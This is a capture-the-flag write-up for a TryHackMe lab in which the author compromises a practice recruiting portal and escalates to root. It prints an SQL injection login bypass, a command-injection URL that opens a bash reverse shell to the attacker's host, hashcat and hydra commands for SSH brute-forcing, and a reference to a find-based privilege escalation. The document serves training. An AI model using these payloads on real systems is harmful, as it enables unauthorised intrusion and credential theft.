---
description: One engagement stands between you and your next title.
---

# WriteUp-Operation Promotion

Category: Red Team

Type: Privilege Escalation

Difficulty: Easy

Link: [https://tryhackme.com/room/operationpromotion](https://tryhackme.com/room/operationpromotion)

## Scenario

You are up for promotion at **Hadron Security**. Your senior lead, Mara, has handed you a solo engagement against **RecruitCorp**, a small recruiting firm with a public-facing portal. Compromise the host, capture the flags, and demonstrate that you are ready for the Penetration Tester title.

Start the VM by clicking the `Start Machine` button at the top-right of the task. You can complete the challenge by connecting through VPN or the AttackBox, which contains all the essential tools.

Allow two to three minutes for all services to start.





Let's start with nmap port which are open on the given machine.&#x20;

```bash
nmap -sS -F -O -sV 10.65.133.48
```

<figure><img src="../.gitbook/assets/Screenshot From 2026-05-23 15-41-53.png" alt=""><figcaption></figcaption></figure>

My next step was to visit the site http://10.65.133.48:80 but it didn't reveal much. Which led me to the next step which directory enumeration of the host.&#x20;

By using the gobuster directory enumeration using the command given below

```bash
gobuster dir -u http://10.65.133.48 -w /usr/share/wordlists/dirb/common.txt
```

gave me list of avail directory. The most interesting was the admin:

<figure><img src="../.gitbook/assets/image (18).png" alt=""><figcaption></figcaption></figure>

The signup page opened. Having no login credentials, I directly tried to do brute force like guessing password and username, along with the network tab open to monitor the changes on the page. So if I can get the post request than I can brute force with Hydra, but it was in vain.&#x20;

<figure><img src="../.gitbook/assets/image (19).png" alt=""><figcaption></figcaption></figure>

My next thought process was that trying the "SQL Injection" which worked instantly using the below format:

Username:&#x20;

```
admin' OR '1'='1' --
```

Password: (Type any password it will be treated as comment.)

You will be logged in. Now in the User lookup trying entering the different number. I thought of Broken Access Control (IDOR) to uncover the hidden  administrative point.&#x20;

After some input, I found a user number =7 which has info req.&#x20;

<figure><img src="../.gitbook/assets/image (20).png" alt=""><figcaption></figcaption></figure>

Visit to given directory and after manipulating the host value in the link you will get this if you open the ping.php

<figure><img src="../.gitbook/assets/Screenshot From 2026-05-23 15-52-23.png" alt=""><figcaption></figcaption></figure>

As you can see the last line, it says the value of host is unsanitised and input is passed directly to shell.  After executing some command the flags were nowhere to be found.

So next intuition was to perform a reverse shell to get direct access of the target machine where the commands are executing through OS Command Injection.&#x20;

Setup this listener in your host terminal.&#x20;

```bash
nc -lvnp 4444
```

Now run below link in the browser to get the reverse shell make sure to use the host IP where  listener is placed not the target machine IP.&#x20;

```bash
http://10.65.132.46/admin/sysmaint-checks/ping.php?host=127.0.0.1;bash+-c+"bash+-i+>%26+/dev/tcp/<YOUR_TRYHACKME_VPN_IP>/4444+0>%261"
```

This must give you the reverse shell. Move to the /home directory. You will find to user, Ubuntu and jford. The jford requires the password to go. I looked for the password hash from /etc/shadow, but we cannot decrypt the password.

So we need to create our own pass list from keywords present. After few working i got the text as highlighted below.

<figure><img src="../.gitbook/assets/image (21).png" alt=""><figcaption></figcaption></figure>

Use the above spring2026 for password creation list as this is the key to it.&#x20;

```bash
echo "spring2026" > jfordpassword.txt
```

```bash
hashcat --stdout jfordpassword.txt -r /usr/share/hashcat/rules/dive.rule > jfordpasslist.txt
```

Now use hydra to brute force.&#x20;

```bash
hydra -l jford -P jfordpasslist.txt 10.65.133.48 ssh    
```

<figure><img src="../.gitbook/assets/image (28).png" alt=""><figcaption></figcaption></figure>

Now use the credentials to login the jford user through ssh.  And find the flag.

<figure><img src="../.gitbook/assets/image (24).png" alt=""><figcaption></figcaption></figure>

For the next flag doing "cat /root/flag.txt" will give you permission denied error.&#x20;

So we find command can be run by jford.&#x20;

<figure><img src="../.gitbook/assets/image (25).png" alt=""><figcaption></figcaption></figure>

Therefore, we move to  [https://gtfobins.org/gtfobins/find/](https://gtfobins.org/gtfobins/find/) and look for executable for find.&#x20;

<figure><img src="../.gitbook/assets/image (26).png" alt=""><figcaption></figcaption></figure>

Then execute the command and find the flag.&#x20;

<figure><img src="../.gitbook/assets/image (27).png" alt=""><figcaption></figcaption></figure>



Happy learning.
